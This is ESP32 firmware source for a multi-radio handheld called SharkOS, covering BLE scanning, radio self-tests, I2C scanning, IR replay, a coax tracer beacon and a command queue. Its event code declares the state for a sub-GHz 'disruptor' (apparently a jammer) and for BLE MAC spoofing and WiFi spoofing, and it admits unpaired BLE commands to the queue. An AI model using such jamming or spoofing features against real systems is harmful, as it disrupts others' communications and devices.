//   blescanner_pBLEScan->start(3, false); // reduced from 5s to 3s to minimize GATT disruption
// }

// void blescanner() {
//   static unsigned long lastPress = 0;

//   if (millis() - lastPress > 200) {
//     if (blescanner_isPressed(BTN_DOWN) && blescanner_selectedIndex < (int)blescanner_devices.size() - 1) {
//       blescanner_selectedIndex++;
//       blescanner_drawMenu();
//       lastPress = millis();
//     } else if (blescanner_isPressed(BTN_UP) && blescanner_selectedIndex > 0) {
//       blescanner_selectedIndex--;
//       blescanner_drawMenu();
//       lastPress = millis();
//     } else if (blescanner_isPressed(BTN_SELECT) && !blescanner_devices.empty()) {
//       blescanner_drawDeviceDetails(blescanner_devices[blescanner_selectedIndex]);
//       delay(3000);
//       blescanner_drawMenu();
//     } else if (blescanner_isPressed(BTN_BACK)) {
//       u8g2.clearBuffer();
//       u8g2.drawStr(0, 20, "Rescanning...");
//       u8g2.sendBuffer();
//       blescanner_scan();
//       blescanner_selectedIndex = 0;
//       blescanner_drawMenu();
//       lastPress = millis();
//     }
//   }
// }

// Active BLE scan.
//
// This kicks off a short, non-blocking BLE observer scan. Results are
// delivered asynchronously through blescanner_AdvertisedDeviceCallbacks::onResult
// (which appends to the global `blescanner_devices` vector). The caller
// (events.ino, CMD_BLE_SCAN_START) clears `blescanner_devices` first, calls
// this, then reads back the collected devices ~5.5s later.
//
// IMPORTANT: We intentionally do NOT call BLEDevice::init() here — the BLE
// stack is already initialised in deviceSetup(). Re-initialising it would
// destroy the "SharkOS" GATT server and drop the control connection (e.g. the
// Flipper / Android app that issued the scan command). A passive scan is used
// so the ESP32's own advertising / active GATT link is disturbed as little as
// possible.
void blescanner_ensure_init() {
  if (!blescanner_pBLEScan) {
    blescanner_pBLEScan = BLE.getScan();
    // wantDuplicates=true so multiple button presses from a connectionless BLE
    // fan/lamp remote during the scan window are all delivered to onResult()!
    blescanner_pBLEScan.setFilterDuplicates(false);
    blescanner_pBLEScan.onResult(blescanner_onResult);
  }
}

void blescanner_scan() {
  blescanner_ensure_init();

  blescanner_pBLEScan.setActiveScan(false);
  blescanner_pBLEScan.setInterval(60);
  blescanner_pBLEScan.setWindow(55);
  blescanner_pBLEScan.onComplete([](BLEScan::Results results) {
    Serial.printf("blescanner_scan: complete, %u unique blast(s)\n", (unsigned)blescanner_devices.size());
    if (blescanner_pBLEScan) blescanner_pBLEScan.clearResults();
  });

  Serial.println("blescanner_scan: starting 2s passive blast/adv scan");
  blescanner_pBLEScan.start(2000);   // v4: duration in ms, non-blocking
}



#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\check-sys-devices.ino"
#include "globals.h"
#include <ArduinoJson.h>
#include <FFat.h>

extern SPIClass cc1101_spi2;
extern ELECHOUSE_CC1101 cc1101_driver_1;
extern ELECHOUSE_CC1101 cc1101_driver_2;
extern LLCC68 lora;

// --- Boot-time radio health flags (defaults = not OK) ---
bool radioOk_cc1101_1 = false;
bool radioOk_cc1101_2 = false;
bool radioOk_lora     = false;
bool radioOk_nfc      = false;
bool radioOk_nrf24    = false;
bool radioOk_nrf24_2  = false;
bool radioOk_ir       = false;

void checksysdevices() {
  Serial.println("checksysdevices: entering");
  Serial.println("checksysdevices: finished");
}

// Boot radio test — called once from setup() after deviceSetup().
// Tests all radios and sets the radioOk_* flags.
// If any radio fails, the LED turns red for 3 seconds.
void bootRadioTest() {
  Serial.println("[bootRadioTest] Testing all radios...");

  // ── CC1101 #1 and #2: already tested during deviceSetup (SPI state guaranteed correct there) ──
  Serial.printf("[bootRadioTest] CC1101 #1: %s\n", radioOk_cc1101_1 ? "OK" : "FAIL");
  Serial.printf("[bootRadioTest] CC1101 #2: %s\n", radioOk_cc1101_2 ? "OK" : "FAIL");

  // ── LoRa (LLCC68): attempt init ──
  {
    int16_t state = loraSmartBegin(915.0f);
    if (state == RADIOLIB_ERR_NONE) {
      radioOk_lora = true;
      Serial.println("[bootRadioTest] LoRa (LLCC68) SPI begin OK");
      lora.standby();
    } else {
      radioOk_lora = false;
      Serial.printf("[bootRadioTest] LoRa (LLCC68) FAIL (state=%d)\n", state);
    }
    digitalWrite(LORA_NSS, HIGH);
  }

  // ── NFC (PN532): already probed in deviceSetup while SPI bus was in correct state ──
  Serial.printf("[bootRadioTest] NFC (PN532): %s\n", radioOk_nfc ? "OK" : "not detected");

  // ── nRF24: attempt begin and check chip present ──
  {
    bool nrfOk = radio1.begin();
    if (nrfOk && radio1.isChipConnected()) {
      radioOk_nrf24 = true;
      Serial.println("[bootRadioTest] nRF24 OK");
      radio1.powerDown();
    } else {
      radioOk_nrf24 = false;
      Serial.println("[bootRadioTest] nRF24 FAIL — not detected");
    }
  }

  // ── IR: initialized in deviceSetup via IrReceiver.begin/IrSender.begin ──
  Serial.printf("[bootRadioTest] IR TX=GPIO%d RX=GPIO%d: %s\n",
    irsenderpin, irrecivepin, radioOk_ir ? "OK" : "not initialized");

  // ── Summary ──
  bool requiredFailed = !radioOk_cc1101_1 || !radioOk_cc1101_2;

  Serial.printf("[bootRadioTest] Summary: CC1101_1=%s CC1101_2=%s LoRa=%s(opt) NFC=%s(opt) nRF24=%s(opt) IR=%s(opt)\n",
    radioOk_cc1101_1 ? "OK" : "FAIL",
    radioOk_cc1101_2 ? "OK" : "FAIL",
    radioOk_lora     ? "OK" : "N/C",
    radioOk_nfc      ? "OK" : "N/C",
    radioOk_nrf24    ? "OK" : "N/C",
    radioOk_ir       ? "OK" : "N/C");

  if (requiredFailed) {
    Serial.println("[bootRadioTest] *** CC1101 FAILURE DETECTED — LED RED 3s ***");
    setColor(255, 0, 0);
    delay(3000);
    // Restore normal LED state — will be overridden by updateStatusLed() in loop()
    setColor(0, 0, 0);
  } else {
    Serial.println("[bootRadioTest] Required radios (CC1101 x2) passed.");
  }
}

// Return a JSON string with radio/device status for the status screen
String getRadioStatusJson() {
  JsonDocument doc;
  doc["device_status"] = true;
  JsonObject radios = doc["radios"].to<JsonObject>();
  radios["cc1101_1"] = radioOk_cc1101_1 ? "ok" : "fail";
  radios["cc1101_2"] = radioOk_cc1101_2 ? "ok" : "fail";
  radios["lora"]     = radioOk_lora     ? "ok" : "not_connected";
  radios["nfc"]      = radioOk_nfc      ? "ok" : "not_connected";
  radios["nrf24"]    = radioOk_nrf24    ? "ok" : "not_connected";
  radios["ir"]       = radioOk_ir       ? "ok" : "not_connected";
  doc["ble_paired"]  = paired;
  doc["ble_connected"] = anyConnected;
  doc["uptime_sec"] = (unsigned long)(millis() / 1000);
  if (g_bootDiagDone) {
    JsonObject diag = doc["diag"].to<JsonObject>();
    diag["cc1101_1to2"] = g_hwDiag.cc1101_1to2 ? "pass" : "fail";
    diag["cc1101_2to1"] = g_hwDiag.cc1101_2to1 ? "pass" : "fail";
    diag["rssi_12"]     = g_hwDiag.cc1101_rssi_12;
    diag["rssi_21"]     = g_hwDiag.cc1101_rssi_21;
    diag["ble_cnt"]     = g_hwDiag.ble_count;
    diag["wifi_cnt"]    = g_hwDiag.wifi_count;
    diag["adc"]         = g_hwDiag.adc_avg;
  }
  String result;
  serializeJson(doc, result);
  return result;
}

// Restored from disabled_modules/i2c-scanner.ino
const char* identifyDevice(uint8_t address) {
  switch (address) {
    case 0x0C: return "FXOS8700";
    case 0x0D: return "FXAS21002";
    case 0x13: return "VCNL4020";
    case 0x1D: return "ADXL345";
    case 0x1E: return "HMC5883L";
    case 0x20: case 0x21: case 0x22: return "PCF8574 I/O Expander";
    case 0x23: return "PCF8574 or BH1750";
    case 0x24: return "PN532 NFC or PCF8574";
    case 0x25: case 0x26: case 0x27: return "PCF8574 I/O Expander";
    case 0x29: return "APDS9960 / VL53L0X / TCS34725";
    case 0x2A: return "MMA8452Q";
    case 0x30: return "VL6180X ToF Sensor";
    case 0x33: return "MLX90640 IR Array";
    case 0x38: return "MCP23017 / FT6236";
    case 0x39: return "TSL2561 Light Sensor";
    case 0x3B: return "Grove OLED Display";
    case 0x3C: return "SSD1306 OLED Display";
    case 0x3D: return "SH1106 OLED Display";
    case 0x3E: return "PN532 NFC Reader (Alt Addr)";
    case 0x40: return "Si7021 / HTU21D / PCA9685";
    case 0x44: case 0x45: return "SHT3x Temp & Humidity";
    case 0x48: return "ADS1115 / TMP102";
    case 0x49: return "ADS1015 / TMP112 / TSL2591";
    case 0x50: return "24C32 EEPROM";
    case 0x51: return "24C64 EEPROM";
    case 0x52: return "24C128 / ADS1115 / VCNL4010 / PN532";
    case 0x53: return "24C256 EEPROM";
    case 0x54: case 0x55: case 0x56: case 0x57: return "AT24Cxx EEPROM";
    case 0x58: return "CCS811 Air Quality";
    case 0x5A: return "MLX90614 / MPR121 Touch";
    case 0x5B: return "SGP30 Gas Sensor";
    case 0x60: return "MCP4725 DAC";
    case 0x61: return "SCD30 CO2 / MCP4726 DAC";
    case 0x66: return "INA226 Power Monitor";
    case 0x68: return "DS1307/DS3231/MPU6050";
    case 0x69: return "MPU9250 / MPU6500";
    case 0x6A: return "LSM6DS3 IMU";
    case 0x6B: return "MPU6000 IMU";
    case 0x6D: return "LPS22HB Pressure Sensor";
    case 0x70: case 0x71: case 0x72: case 0x73:
    case 0x74: case 0x75: return "TCA9548A I2C Switch";
    case 0x76: return "BME280 / BMP280";
    case 0x77: return "BMP180 / BMP085 / BME280";
    default: return "Unknown Device";
  }
}

void i2cScan() {
  Wire.begin(41, 42); // External header pins (avoids GPIO 8/9 LoRa BUSY & CC1101 #2 GDO2)
  JsonDocument doc;
  JsonObject obj = doc["i2c_scan"].to<JsonObject>();
  JsonArray devs = obj["devices"].to<JsonArray>();
  JsonArray names = obj["names"].to<JsonArray>();
  for (uint8_t addr = 1; addr < 127; addr++) {
    Wire.beginTransmission(addr);
    if (Wire.endTransmission() == 0) {
      char hex[8];
      snprintf(hex, sizeof(hex), "0x%02X", addr);
      devs.add(hex);
      names.add(identifyDevice(addr));
    }
  }
  Wire.end();
  pinMode(CSN2_PIN, OUTPUT);
  digitalWrite(CSN2_PIN, HIGH); // restore optional nRF24 #2 CS high after shared pin scan
  obj["count"] = devs.size();
  String out;
  serializeJson(doc, out);
  notifyStatus(out.c_str());
}

// Restored from disabled_modules/data-usage.ino
void datausage() {
  size_t freeHeap = heap_caps_get_free_size(MALLOC_CAP_DEFAULT);
  size_t totalHeap = heap_caps_get_total_size(MALLOC_CAP_DEFAULT);
  int ramPct = totalHeap ? (int)(100 - ((freeHeap * 100) / totalHeap)) : 0;
  uint32_t flashSize = ESP.getFlashChipSize();
  uint32_t flashUsed = ESP.getSketchSize();
  int flashPct = flashSize ? (int)((flashUsed * 100) / flashSize) : 0;
  esp_chip_info_t ci;
  esp_chip_info(&ci);
  JsonDocument doc;
  JsonObject u = doc["data_usage"].to<JsonObject>();
  u["ram_free"] = (unsigned long)freeHeap;
  u["ram_total"] = (unsigned long)totalHeap;
  u["ram_pct"] = ramPct;
  u["flash_used"] = flashUsed;
  u["flash_total"] = flashSize;
  u["flash_pct"] = flashPct;
  u["temp_c"] = temperatureRead();
  u["cores"] = ci.cores;
  u["rev"] = ci.revision;
  String out;
  serializeJson(doc, out);
  notifyStatus(out.c_str());
}

// Restored from disabled_modules/INFRARED-READ-SAVED.ino (uses v4 IrSender + FFat)
void replayRaw(const String& data) {
  const int maxLen = 200;
  uint16_t raw[maxLen];
  int index = 0;
  char buf[data.length() + 1];
  data.toCharArray(buf, sizeof(buf));
  char* tok = strtok(buf, ",");
  while (tok != nullptr && index < maxLen) {
    raw[index++] = (uint16_t)atoi(tok);
    tok = strtok(nullptr, ",");
  }
  if (index > 0) IrSender.sendRaw(raw, index, 38);
}

void irSavedList() {
  JsonDocument doc;
  JsonArray files = doc["ir_saved"].to<JsonArray>();
  if (ensureStorageMounted()) {
    File dir = FFat.open("/");
    if (dir) {
      File entry;
      while ((entry = dir.openNextFile())) {
        if (!entry.isDirectory()) {
          String name = String(entry.name());
          if (name.endsWith(".ir") && files.size() < 20) files.add(name);
        }
        entry.close();
      }
      dir.close();
    }
  }
  String out;
  serializeJson(doc, out);
  notifyStatus(out.c_str());
}

// Restored from disabled_modules/oscilloscope.ino (computes real zero-crossing freq)
void oscilloscopeReadStats() {
  const int N = 60;
  int vals[N];
  int mn = 4095, mx = 0;
  long sum = 0;
  unsigned long t0 = micros();
  for (int i = 0; i < N; i++) {
    int v = analogRead(ANALOG_PIN);
    vals[i] = v;
    if (v < mn) mn = v;
    if (v > mx) mx = v;
    sum += v;
    delayMicroseconds(100);
  }
  unsigned long dtUs = micros() - t0;
  int mid = (mn + mx) / 2;
  int crossings = 0;
  for (int i = 1; i < N; i++) {
    if ((vals[i - 1] < mid && vals[i] >= mid) || (vals[i - 1] >= mid && vals[i] < mid)) crossings++;
  }
  float freqHz = (dtUs > 0 && crossings >= 2) ? ((crossings / 2.0f) * 1000000.0f / dtUs) : 0.0f;
  JsonDocument doc;
  JsonObject o = doc["oscilloscope"].to<JsonObject>();
  o["min"] = mn;
  o["max"] = mx;
  o["vpp"] = (mx - mn) * 3.3f / 4095.0f;
  o["avg"] = (sum / (float)N) * 3.3f / 4095.0f;
  o["freq_hz"] = freqHz;
  String out;
  serializeJson(doc, out);
  notifyStatus(out.c_str());
}

bool ensureStorageMounted() {
  static bool mounted = false;
  if (!mounted) {
    mounted = FFat.begin(true);
  }
  return mounted;
}

void sdinfo_readStats() {
  bool mounted = ensureStorageMounted();
  JsonDocument doc;
  JsonObject sd = doc["sd_info"].to<JsonObject>();
  sd["mounted"] = mounted;
  sd["fs"]      = "FFat";
  if (mounted) {
    size_t total = FFat.totalBytes();
    size_t used  = FFat.usedBytes();
    sd["total_kb"] = (unsigned long)(total / 1024);
    sd["used_kb"]  = (unsigned long)(used / 1024);
    sd["free_kb"]  = (unsigned long)((total - used) / 1024);
  } else {
    sd["note"] = "FFat partition mount failed";
  }
  String out;
  serializeJson(doc, out);
  notifyStatus(out.c_str());
}




   





    

   




#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\coax_beacon.ino"
#include "globals.h"
#include <ArduinoJson.h>

extern ELECHOUSE_CC1101 cc1101_driver_1;
extern ELECHOUSE_CC1101 cc1101_driver_2;
extern bool radioOk_cc1101_1;
extern bool radioOk_cc1101_2;

// Coax Cable Tracer Coded Beacon state
// Transmits a repeating 8-bit ID pattern (0xD2 = 11010010, 60ms/bit, 480ms/frame)
// so the Flipper A7 matched-filter correlator only triggers on THIS exact cable
// even at weak signal levels (~25 mV), rejecting random metal, DC ground, and noise.
bool                 g_coaxActive       = false;
int                  g_coaxRadio        = 1;        // 1 = CC1101 #1 (FSPI), 2 = CC1101 #2 (HSPI)
float                g_coaxFreqMhz      = 433.92f;  // Default 433.92 MHz
int                  g_coaxPowerDbm     = 10;       // Default +10 dBm (CC1101 max)
uint16_t             g_coaxOnMs         = 60;       // 60 ms per bit
uint16_t             g_coaxOffMs        = 60;       // 60 ms per bit
static const uint8_t kCoaxIdPattern     = 0xD2;     // 11010010 (balanced, asymmetric)
static uint8_t       g_coaxBitIdx       = 0;
static bool          g_coaxTxOn         = false;
static unsigned long g_coaxLastToggleMs = 0;

static ELECHOUSE_CC1101& coaxActiveDriver() {
  return (g_coaxRadio == 2) ? cc1101_driver_2 : cc1101_driver_1;
}

static ELECHOUSE_CC1101& coaxIdleDriver() {
  return (g_coaxRadio == 2) ? cc1101_driver_1 : cc1101_driver_2;
}

static void coaxDeassertPeerCS() {
  digitalWrite(PN532SS_PIN, HIGH);
  digitalWrite(CSN1_PIN, HIGH);
  digitalWrite(LORA_NSS, HIGH);
}

static int coaxClampPower(int p) {
  if (p <= -30) return -30;
  if (p <= -20) return -20;
  if (p <= -15) return -15;
  if (p <= -10) return -10;
  if (p <= 0)   return 0;
  if (p <= 5)   return 5;
  if (p <= 7)   return 7;
  return 10;
}

String coaxBeaconStatusJson() {
  JsonDocument doc;
  JsonObject cb = doc["coax_beacon"].to<JsonObject>();
  cb["active"] = g_coaxActive;
  cb["radio"] = g_coaxRadio;
  cb["freq_mhz"] = g_coaxFreqMhz;
  cb["power_dbm"] = g_coaxPowerDbm;
  cb["on_ms"] = g_coaxOnMs;
  cb["off_ms"] = g_coaxOffMs;
  cb["r1_ok"] = radioOk_cc1101_1;
  cb["r2_ok"] = radioOk_cc1101_2;
  String out;
  serializeJson(doc, out);
  return out;
}

void coaxBeaconStop() {
  if (g_coaxActive || g_coaxTxOn) {
    coaxDeassertPeerCS();
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    Serial.println("[CoaxBeacon] Stopped");
  }
  g_coaxActive = false;
  g_coaxTxOn = false;
}

bool coaxBeaconStart(int radio, float freqMhz, int powerDbm, uint16_t onMs, uint16_t offMs) {
  coaxBeaconStop();

  g_coaxRadio = (radio == 2) ? 2 : 1;
  if (freqMhz >= 300.0f && freqMhz <= 928.0f) {
    g_coaxFreqMhz = freqMhz;
  }
  g_coaxPowerDbm = coaxClampPower(powerDbm);
  if (onMs >= 20 && onMs <= 2000) g_coaxOnMs = onMs;
  if (offMs >= 20 && offMs <= 2000) g_coaxOffMs = offMs;

  coaxDeassertPeerCS();
  delay(2);

  // Keep non-selected CC1101 safely idle
  ELECHOUSE_CC1101& idleDrv = coaxIdleDriver();
  idleDrv.SpiStrobe(CC1101_SIDLE);

  // Configure selected CC1101 (SRES + RegConfigSettings per CC1101 rule)
  ELECHOUSE_CC1101& drv = coaxActiveDriver();
  drv.SpiStrobe(CC1101_SIDLE);
  drv.SpiStrobe(CC1101_SRES);
  delay(2);
  drv.RegConfigSettings();

  // Async unmodulated carrier mode: 2-FSK + PKTCTRL0=0x32 (async serial, infinite)
  // SetTx() outputs a clean carrier at g_coaxFreqMhz; SIDLE turns it cleanly off.
  drv.setModulation(0);
  drv.setMHZ(g_coaxFreqMhz);
  drv.setPA(g_coaxPowerDbm);
  drv.SpiWriteReg(CC1101_PKTCTRL0, 0x32);
  drv.SpiWriteReg(CC1101_MDMCFG2, 0x00); // 2-FSK, no sync word

  g_coaxActive = true;
  g_coaxBitIdx = 0;
  g_coaxTxOn = ((kCoaxIdPattern & 0x80) != 0);
  g_coaxLastToggleMs = millis();
  if (g_coaxTxOn) drv.SetTx();
  else drv.SpiStrobe(CC1101_SIDLE);

  Serial.printf("[CoaxBeacon] START radio=#%d freq=%.2f MHz pwr=%d dBm id=0x%02X bit=%u ms\n",
                g_coaxRadio, g_coaxFreqMhz, g_coaxPowerDbm, kCoaxIdPattern, g_coaxOnMs);
  return true;
}

void coaxBeaconTick() {
  if (!g_coaxActive) return;
  unsigned long now = millis();
  if (now - g_coaxLastToggleMs < g_coaxOnMs) return;
  g_coaxLastToggleMs = now;

  g_coaxBitIdx = (g_coaxBitIdx + 1) & 0x07;
  bool wantTx = ((kCoaxIdPattern >> (7 - g_coaxBitIdx)) & 0x01) != 0;
  if (wantTx != g_coaxTxOn) {
    ELECHOUSE_CC1101& drv = coaxActiveDriver();
    coaxDeassertPeerCS();
    if (wantTx) drv.SetTx();
    else drv.SpiStrobe(CC1101_SIDLE);
    g_coaxTxOn = wantTx;
  }
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
#include "Arduino.h"
#include "transceivers.h"
#include "globals.h"
#include "events.h"
#include "commands.h"
#include <ArduinoJson.h>
#include <Preferences.h>
#include <vector>
#include <WiFi.h>
#include <WiFiUdp.h>
#include <BLE.h>
extern void subghzAutolockStep(int threshDbm);
extern void blescanner_ensure_init();
extern BLEScan blescanner_pBLEScan;
#include <FFat.h>
#include <Update.h>
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

// Status / firmware externs used by the event subsystem
extern void notifyStatus(const char *s);
extern int batteryPercent; 
extern bool paired;        // persistent auth flag (from HIZMOS_OLED_U8G2lib.ino)
extern bool pairingMode;   // pairing mode enabled/disabled
extern Preferences prefs;  // NVS storage (initialized during device setup)

// Hooks provided by hardware-utils for polling transceivers and base64 encoding
extern void runTransceiverPollTasks();
extern String base64_encode(const uint8_t *data, size_t len);
extern void hw_send_status_protobuf(bool is_scanning,
                                    int battery_percent,
                                    bool cc1101_1_connected,
                                    bool cc1101_2_connected,
                                    bool lora_connected,
                                    bool nfc_connected,
                                    bool wifi_connected,
                                    bool bluetooth_connected,
                                    bool ir_connected,
                                    bool serial_connected);
extern bool cc1101Connected();
extern bool cc1101_2Connected();

// BLE emulator (defined in ble-emulator.ino)
extern String ble_emulate_start(const String &name, const String &serviceUuid,
                                const String &manufacturerHex, const String &macStr,
                                bool spoofMac, const String &rawHex,
                                uint32_t durationMs, uint16_t goes,
                                bool maxPower);
extern String ble_emulate_stop();
extern String jammerDetectScanOnce(int threshDbm, bool recalibrate, bool verifyFullSecond = false);
extern void jammerDetectResetBaseline();
extern volatile uint32_t g_wifiDeauthCount;
extern volatile uint32_t g_wifiMgmtBurst;

// Buffered signal representation used by events enqueueing
struct BufferedSignal {
  std::vector<uint8_t> payload;
  float frequency_mhz;
  int32_t rssi;
  uint64_t timestamp_ms;
};

// Per-module buffers
static const int RADIO_MODULE_COUNT = 8;
static std::vector<BufferedSignal> radioBuffers[RADIO_MODULE_COUNT];
static size_t radioBufferBytes[RADIO_MODULE_COUNT] = {0};
static size_t radioBufferCount[RADIO_MODULE_COUNT] = {0};
static unsigned long radioLastReceivedMs[RADIO_MODULE_COUNT] = {0};
static const int RADIO_SIGNAL_EVENT_COUNT = 50; // flush threshold for event-counted modules (subghz)

// Forward: flush buffer for given module index
static void events_flush_radio_buffer(int moduleIdx);
static void send_status_snapshot_protobuf();
static void set_scan_modulation_single(const String &value);
static void set_scan_modulation_pair(const String &v1, const String &v2);
static void set_scan_modulation_index(size_t idx, const String &value);
static bool scan_modulation_contains(const String &value);
static String scan_modulation_joined();

// Enqueue raw packet bytes from transceivers. Called from hardware-utils.
// forward to hardware helper for immediate protobuf sends
extern void hw_send_radio_signal_protobuf(int module, float frequency_mhz, int32_t rssi, const uint8_t* data, size_t len, const char* extra);

void events_enqueue_radio_bytes(int module, const uint8_t* data, size_t len, float frequency_mhz, int32_t rssi) {
  if (module < 0 || module >= RADIO_MODULE_COUNT) return;
  BufferedSignal bs;
  bs.payload.assign(data, data + len);
  bs.frequency_mhz = frequency_mhz;
  bs.rssi = rssi;
  bs.timestamp_ms = (uint64_t)millis();
  radioBuffers[module].push_back(std::move(bs));
  radioBufferBytes[module] += len;
  radioBufferCount[module] += 1;
  radioLastReceivedMs[module] = millis();

  // For sub-ghz modules (CC1101_1/2, LORA) flush when we reach event-count threshold
  // Use a lower threshold when smart disruptor is active so the chart updates frequently
  int flushThresh = (disruptorActive == "smart") ? 4 : RADIO_SIGNAL_EVENT_COUNT;
  if (module == (int)CC1101_1 || module == (int)CC1101_2 || module == (int)LORA) {
    if ((int)radioBufferCount[module] >= flushThresh) {
      events_flush_radio_buffer(module);
    }
  } else {
    // For other modules flush on bytes threshold (legacy behavior)
    if (radioBufferBytes[module] >= RADIO_SIGNAL_BUFFER_SIZE) {
      events_flush_radio_buffer(module);
    }
  }
}

// --- Disruptor runtime state (definitions) ---
// `disruptorActive` values: "none", "yes", "smart"
String disruptorActive = String("none");
bool   disruptor_needs_init = true;

// Regular disruptor saved config
float disruptor_radio1_start_mhz = 0.0f;
float disruptor_radio1_stop_mhz = 0.0f;
String disruptor_radio1_power = String("LOW");
float disruptor_radio2_start_mhz = 0.0f;
float disruptor_radio2_stop_mhz = 0.0f;
String disruptor_radio2_power = String("LOW");

// Smart disruptor saved config
int smart_disruptor_duration = 0;
String smart_disruptor_unit = String("sec");
int smart_disruptor_rssi_floor = -999;
String smart_disruptor_radio1_power = String("LOW");
String smart_disruptor_radio2_power = String("LOW");
float smart_disruptor_start_mhz = 423.0f;
float smart_disruptor_stop_mhz  = 443.0f;
float smart_disruptor_best_freq = 0.0f; // 0 = no saved freq (first run)
bool smart_disruptor_needs_init = false;


static void events_check_radio_idle_flush() {
  unsigned long now = millis();
  for (int i = 0; i < RADIO_MODULE_COUNT; ++i) {
    if (radioBuffers[i].empty()) continue;
    if (radioLastReceivedMs[i] == 0) continue;
    if ((now - radioLastReceivedMs[i]) >= RADIO_SIGNAL_IDLE_TIMEOUT_MS) {
      events_flush_radio_buffer(i);
    }
  }
}

static void events_flush_radio_buffer(int moduleIdx) {
  if (moduleIdx < 0 || moduleIdx >= RADIO_MODULE_COUNT) return;
  if (radioBuffers[moduleIdx].empty()) return;

  // Build a lightweight JSON batch string to send over notifyStatus()
  String out;
  out.reserve(256);
  out += "{\"type\":\"radio-batch\",\"module\":";
  out += String(moduleIdx);
  out += ",\"signals\":[";

  bool first = true;
  for (auto &bs : radioBuffers[moduleIdx]) {
    if (!first) out += ',';
    first = false;
    String b64 = base64_encode(bs.payload.data(), bs.payload.size());
    out += "{";
    out += "\"timestamp_ms\":"; out += String(bs.timestamp_ms);
    out += ",\"module\":"; out += String(moduleIdx);
    out += ",\"frequency_mhz\":"; out += String(bs.frequency_mhz, 6);
    out += ",\"rssi\":"; out += String(bs.rssi);
    out += ",\"payload\":\""; out += b64; out += "\"";
    out += "}";
  }

  out += "]}";

  // send via notifyStatus which abstracts BLE/Serial transport
  notifyStatus(out.c_str());

  // clear buffer
  radioBuffers[moduleIdx].clear();
  radioBufferBytes[moduleIdx] = 0;
  radioBufferCount[moduleIdx] = 0;
  radioLastReceivedMs[moduleIdx] = 0;
}

static void send_status_snapshot_protobuf() {
  bool isScanning = scanningRadio;
  bool cc1 = cc1101Connected();
  bool cc2 = cc1101_2Connected();
  bool loraConnected = (loraTx != nullptr);
  bool nfcConnected = (nfc.getFirmwareVersion() != 0);
  bool wifiConnected = (WiFi.getMode() != WIFI_MODE_NULL);
  bool bluetoothConnected = anyConnected;
  bool irConnected = true;
  bool serialConnected = true;

  hw_send_status_protobuf(isScanning,
                          batteryPercent,
                          cc1,
                          cc2,
                          loraConnected,
                          nfcConnected,
                          wifiConnected,
                          bluetoothConnected,
                          irConnected,
                          serialConnected);
}

static void set_scan_modulation_single(const String &value) {
  scanModulation.clear();
  if (value.length() > 0) scanModulation.push_back(value);
}

static void set_scan_modulation_pair(const String &v1, const String &v2) {
  scanModulation.clear();
  if (v1.length() > 0) scanModulation.push_back(v1);
  if (v2.length() > 0) {
    if (scanModulation.empty() || scanModulation[0] != v2) scanModulation.push_back(v2);
  }
  if (scanModulation.size() > 2) scanModulation.resize(2);
}

static void set_scan_modulation_index(size_t idx, const String &value) {
  if (idx > 1) return;
  while (scanModulation.size() <= idx) scanModulation.push_back("");
  scanModulation[idx] = value;
  if (scanModulation.size() > 2) scanModulation.resize(2);
  while (!scanModulation.empty() && scanModulation.back().length() == 0) {
    scanModulation.pop_back();
  }
}

static bool scan_modulation_contains(const String &value) {
  for (const auto &item : scanModulation) {
    if (item == value) return true;
  }
  return false;
}

static String scan_modulation_joined() {
  String out;
  for (size_t i = 0; i < scanModulation.size(); ++i) {
    if (scanModulation[i].length() == 0) continue;
    if (out.length() > 0) out += ",";
    out += scanModulation[i];
  }
  return out;
}

// Simple ring-buffer queue for incoming BLE command strings
static const int EVENT_QUEUE_SIZE = 12;
static String eventQueue[EVENT_QUEUE_SIZE];
static int eventHead = 0;
static int eventTail = 0;
static int eventCount = 0;
static portMUX_TYPE eventQueueMux = portMUX_INITIALIZER_UNLOCKED;

void events_init() {
  portENTER_CRITICAL(&eventQueueMux);
  eventHead = eventTail = eventCount = 0;
  portEXIT_CRITICAL(&eventQueueMux);
}

bool events_enqueue_command(const String &cmd) {
  portENTER_CRITICAL(&eventQueueMux);
  if (eventCount >= EVENT_QUEUE_SIZE) {
    portEXIT_CRITICAL(&eventQueueMux);
    // queue full
    return false;
  }
  eventQueue[eventTail] = cmd;
  eventTail = (eventTail + 1) % EVENT_QUEUE_SIZE;
  eventCount++;
  portEXIT_CRITICAL(&eventQueueMux);
  return true;
}

// Central BLE -> events wrapper.  
// This used to drop every incoming command when the unit was unpaired,
// which meant the BLE write log looked successful even though nothing
// ever executed.  We now always enqueue the string; pairing restrictions
// are enforced later by the dispatcher if required.
void bluetooth_receive_command(const String &cmd) {
  // Use critical section for Serial to prevent garbled output if interrupt occurs during print
  portENTER_CRITICAL(&eventQueueMux);
  Serial.print("enqueue BLE command: "); Serial.println(cmd);
  portEXIT_CRITICAL(&eventQueueMux);

  if (!events_enqueue_command(cmd)) {
    Serial.println("Event queue full — dropping BLE command");
    notifyStatus("ERROR:event_queue_full");
  } else {
    // Force yield to ensure main loop gets a chance
    taskYIELD();
  }
}

static String events_dequeue() {
  portENTER_CRITICAL(&eventQueueMux);
  if (eventCount == 0) {
    portEXIT_CRITICAL(&eventQueueMux);
    return String("");
  }
  String s = eventQueue[eventHead];
  eventHead = (eventHead + 1) % EVENT_QUEUE_SIZE;
  eventCount--;
  portEXIT_CRITICAL(&eventQueueMux);
  return s;
}

// ---------------------------
// Background (single) scan-loop manager
// - Only one background "scan loop" may run at a time. Starting any new
//   loop will stop the previously running one.
// - Background tasks are called from `events_process_one()` (non-blocking)
//   on a periodic interval and must not block the main loop.
// ---------------------------

enum ActiveScanKind {
  SCAN_NONE = 0,
  SCAN_WIFI_SNIFFER,
  SCAN_WIFI_CAPTURE,
  SCAN_WIFI_SPOOFER,
  SCAN_BLE,
  SCAN_NRF,
  SCAN_SUBGHZ,
  SCAN_OSCILLOSCOPE,
  SCAN_I2C,
  SCAN_NFC_POLL,
  SCAN_SENSOR_STREAM,
  SCAN_GPIO_MONITOR,
  SCAN_STATUS_REPORT,
  SCAN_JAMMER_DETECT
};

typedef void (*bg_task_fn_t)();
static ActiveScanKind activeScan = SCAN_NONE;
static bg_task_fn_t activeScanFn = nullptr;
static unsigned long activeScanIntervalMs = 1000;
